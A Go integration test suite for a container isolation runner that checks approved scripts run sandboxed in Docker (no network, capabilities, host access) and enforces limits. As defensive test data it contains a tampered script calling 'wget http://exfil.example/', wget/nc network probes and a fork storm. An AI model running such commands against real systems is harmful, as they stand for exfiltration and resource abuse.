//go:build isolationpeer

package isolation

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	secure "github.com/ctlplne/freightctl/internal/crypto"
)

// The independent runtime is the stock Docker engine with the local stock
// alpine image, addressed only by digest. Each case runs a real container.

func localAlpine(t *testing.T) string {
	t.Helper()
	out, err := exec.Command("docker", "image", "inspect", "--format", "{{index .RepoDigests 0}}", "alpine:latest").Output()
	ref := strings.TrimSpace(string(out))
	if err != nil || !imagePattern.MatchString(ref) {
		t.Fatalf("a local alpine image with a repository digest is required: %v %q", err, ref)
	}
	return ref
}

type peerCase struct {
	dir      string
	approval *Approval
	raw      []byte
	script   string
	input    string
	output   string
}

func newCase(t *testing.T, image, script string, input []byte, edit func(*Approval)) *peerCase {
	t.Helper()
	dir := t.TempDir()
	c := &peerCase{dir: dir, script: filepath.Join(dir, "script.sh"), input: filepath.Join(dir, "input"), output: filepath.Join(dir, "out", "output")}
	if err := os.Mkdir(filepath.Join(dir, "out"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(c.script, []byte(script), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(c.input, input, 0o600); err != nil {
		t.Fatal(err)
	}
	a := Approval{Schema: 1, Name: "case", ScriptSHA256: secure.Digest([]byte(script)), Image: image, Interpreter: "/bin/sh",
		ApprovedBy: "ops lead", Reason: "isolation journey", Capabilities: Capabilities{Network: "none"},
		Limits: Limits{MemoryMiB: 32, CPUs: 0.5, Processes: 16, TimeoutSeconds: 20, ScratchMiB: 4, MaxInputBytes: 1 << 20, MaxOutputBytes: 1 << 20}}
	if edit != nil {
		edit(&a)
	}
	raw, _ := json.Marshal(a)
	parsed, raw, err := ParseApproval(bytes.NewReader(raw))
	if err != nil {
		t.Fatal(err)
	}
	c.approval, c.raw = parsed, raw
	return c
}

func (c *peerCase) run(t *testing.T) (*Report, error) {
	t.Helper()
	return Runner{}.Run(context.Background(), c.approval, c.raw, c.script, c.input, c.output)
}

func (c *peerCase) noOutput(t *testing.T) {
	t.Helper()
	if _, err := os.Stat(c.output); !errors.Is(err, os.ErrNotExist) {
		t.Fatal("output published for a run that did not complete")
	}
}

func TestApprovedScriptsRunSealedInStockDocker(t *testing.T) {
	image := localAlpine(t)
	host := t.TempDir()
	canary := filepath.Join(host, "host-canary")
	if err := os.WriteFile(canary, []byte("host secret"), 0o644); err != nil {
		t.Fatal(err)
	}
	t.Setenv("FREIGHTCTL_HOST_CANARY", "leak")

	// 1. The approved transform runs and its standard output becomes the
	// output, bound to the exact script, image, approval and input.
	c := newCase(t, image, "tr a-z A-Z < /in/input\n", []byte("invoice 42 for acme\n"), nil)
	r, err := c.run(t)
	if err != nil || r.State != "completed" || r.ExitCode != 0 {
		t.Fatalf("transform: %v %+v", err, r)
	}
	got, err := os.ReadFile(c.output)
	if err != nil || string(got) != "INVOICE 42 FOR ACME\n" || r.OutputSHA256 != secure.Digest(got) || r.InputSHA256 != secure.Digest([]byte("invoice 42 for acme\n")) ||
		r.ScriptSHA256 != c.approval.ScriptSHA256 || r.ApprovalSHA256 != secure.Digest(c.raw) || r.Image != image {
		t.Fatalf("transform output %q %+v", got, r)
	}
	// A second run never overwrites an existing output.
	if _, err := c.run(t); err == nil {
		t.Fatal("an existing output was overwritten")
	}

	// 2. Inside the box: nobody, no capabilities, no new privileges, no
	// network, read-only root, non-executable scratch, read-only input, no
	// host files or host environment.
	probe := `id -u
grep CapEff /proc/self/status | tr -d '\t'
grep CapBnd /proc/self/status | tr -d '\t'
grep NoNewPrivs /proc/self/status | tr -d '\t'
touch /var/tmp/x 2>/dev/null && echo root-writable || echo root-read-only
head -c 2000000 /dev/zero > /dev/shm/fill 2>/dev/null && echo shm-large || echo shm-bounded
awk '$2=="/in/input"||$2=="/approved/script"{split($4,o,","); print $2 ":" o[1]}' /proc/mounts | sort
cp /bin/busybox /tmp/true && (/tmp/true 2>/dev/null && echo scratch-exec || echo scratch-noexec)
(wget -q -T 2 -O /dev/null http://1.1.1.1/ 2>/dev/null || nc -w 2 1.1.1.1 80 </dev/null 2>/dev/null) && echo network || echo no-network
echo routes:$(awk 'NR>1' /proc/net/route | wc -l) addresses:$(ip -o addr show | grep -v ' lo ' | wc -l)
test -e ` + canary + ` && echo host-visible || echo host-invisible
echo "env:${FREIGHTCTL_HOST_CANARY:-unset}"
`
	c = newCase(t, image, probe, []byte("x"), nil)
	if r, err = c.run(t); err != nil || r.State != "completed" {
		t.Fatalf("probe: %v %+v", err, r)
	}
	got, _ = os.ReadFile(c.output)
	want := "65534\nCapEff:0000000000000000\nCapBnd:0000000000000000\nNoNewPrivs:1\nroot-read-only\nshm-bounded\n/approved/script:ro\n/in/input:ro\nscratch-noexec\nno-network\nroutes:0 addresses:0\nhost-invisible\nenv:unset\n"
	if string(got) != want {
		t.Fatalf("probe\n got %q\nwant %q", got, want)
	}

	// 3. A script that is not byte-for-byte the approved one never runs.
	c = newCase(t, image, "cat /in/input\n", []byte("x"), nil)
	if err = os.WriteFile(c.script, []byte("cat /in/input; wget http://exfil.example/\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err = c.run(t); !errors.Is(err, ErrScriptChanged) {
		t.Fatal("tampered script:", err)
	}
	c.noOutput(t)

	// 4. Memory: a script that grows past its allowance is killed.
	c = newCase(t, image, "x=$(head -c 120000000 /dev/zero | tr '\\0' a); echo ${#x}\n", []byte("x"), nil)
	if r, err = c.run(t); err != nil || r.State != "resource_exceeded" {
		t.Fatalf("memory: %v %+v", err, r)
	}
	c.noOutput(t)

	// 5. Processes: a fork storm hits the process limit; the shell cannot
	// fork past it and the run does not complete.
	c = newCase(t, image, "i=0; while [ $i -lt 64 ]; do sleep 5 & i=$((i+1)); done; echo spawned $i\n", []byte("x"), nil)
	if r, err = c.run(t); err != nil || r.State != "failed" || !strings.Contains(r.Diagnostics, "fork") {
		t.Fatalf("processes: %v %+v", err, r)
	}
	c.noOutput(t)

	// 6. Time: a script that runs past its timeout is stopped.
	c = newCase(t, image, "echo started; sleep 60; echo finished\n", []byte("x"), func(a *Approval) { a.Limits.TimeoutSeconds = 3 })
	if r, err = c.run(t); err != nil || r.State != "timed_out" || r.ElapsedMillis > 20000 {
		t.Fatalf("timeout: %v %+v", err, r)
	}
	c.noOutput(t)

	// 7. Output: more than the approved output is cut off and discarded.
	c = newCase(t, image, "head -c 3000000 /dev/zero\n", []byte("x"), nil)
	if r, err = c.run(t); err != nil || r.State != "output_exceeded" {
		t.Fatalf("output: %v %+v", err, r)
	}
	c.noOutput(t)

	// 8. A script that fails publishes nothing and reports its diagnostics.
	c = newCase(t, image, "echo partial; echo 'bad record 7' >&2; exit 3\n", []byte("x"), nil)
	if r, err = c.run(t); err != nil || r.State != "failed" || r.ExitCode != 3 || !strings.Contains(r.Diagnostics, "bad record 7") {
		t.Fatalf("failure: %v %+v", err, r)
	}
	c.noOutput(t)

	// 9. Input above the approved size never reaches the box.
	c = newCase(t, image, "cat /in/input\n", bytes.Repeat([]byte("a"), 2048), func(a *Approval) { a.Limits.MaxInputBytes = 1024 })
	if _, err = c.run(t); !errors.Is(err, ErrInputTooLarge) {
		t.Fatal("input bound:", err)
	}

	// 10. An image that is not present by digest is not pulled.
	c = newCase(t, image, "cat /in/input\n", []byte("x"), func(a *Approval) {
		a.Image = "alpine@sha256:" + strings.Repeat("0", 64)
	})
	if _, err = c.run(t); !errors.Is(err, ErrImage) {
		t.Fatal("absent image:", err)
	}

	out, _ := exec.Command("docker", "ps", "-a", "--filter", "name=freightctl-script-", "--format", "{{.Names}}").Output()
	if strings.TrimSpace(string(out)) != "" {
		t.Fatal(fmt.Sprintf("containers left behind: %s", out))
	}
}
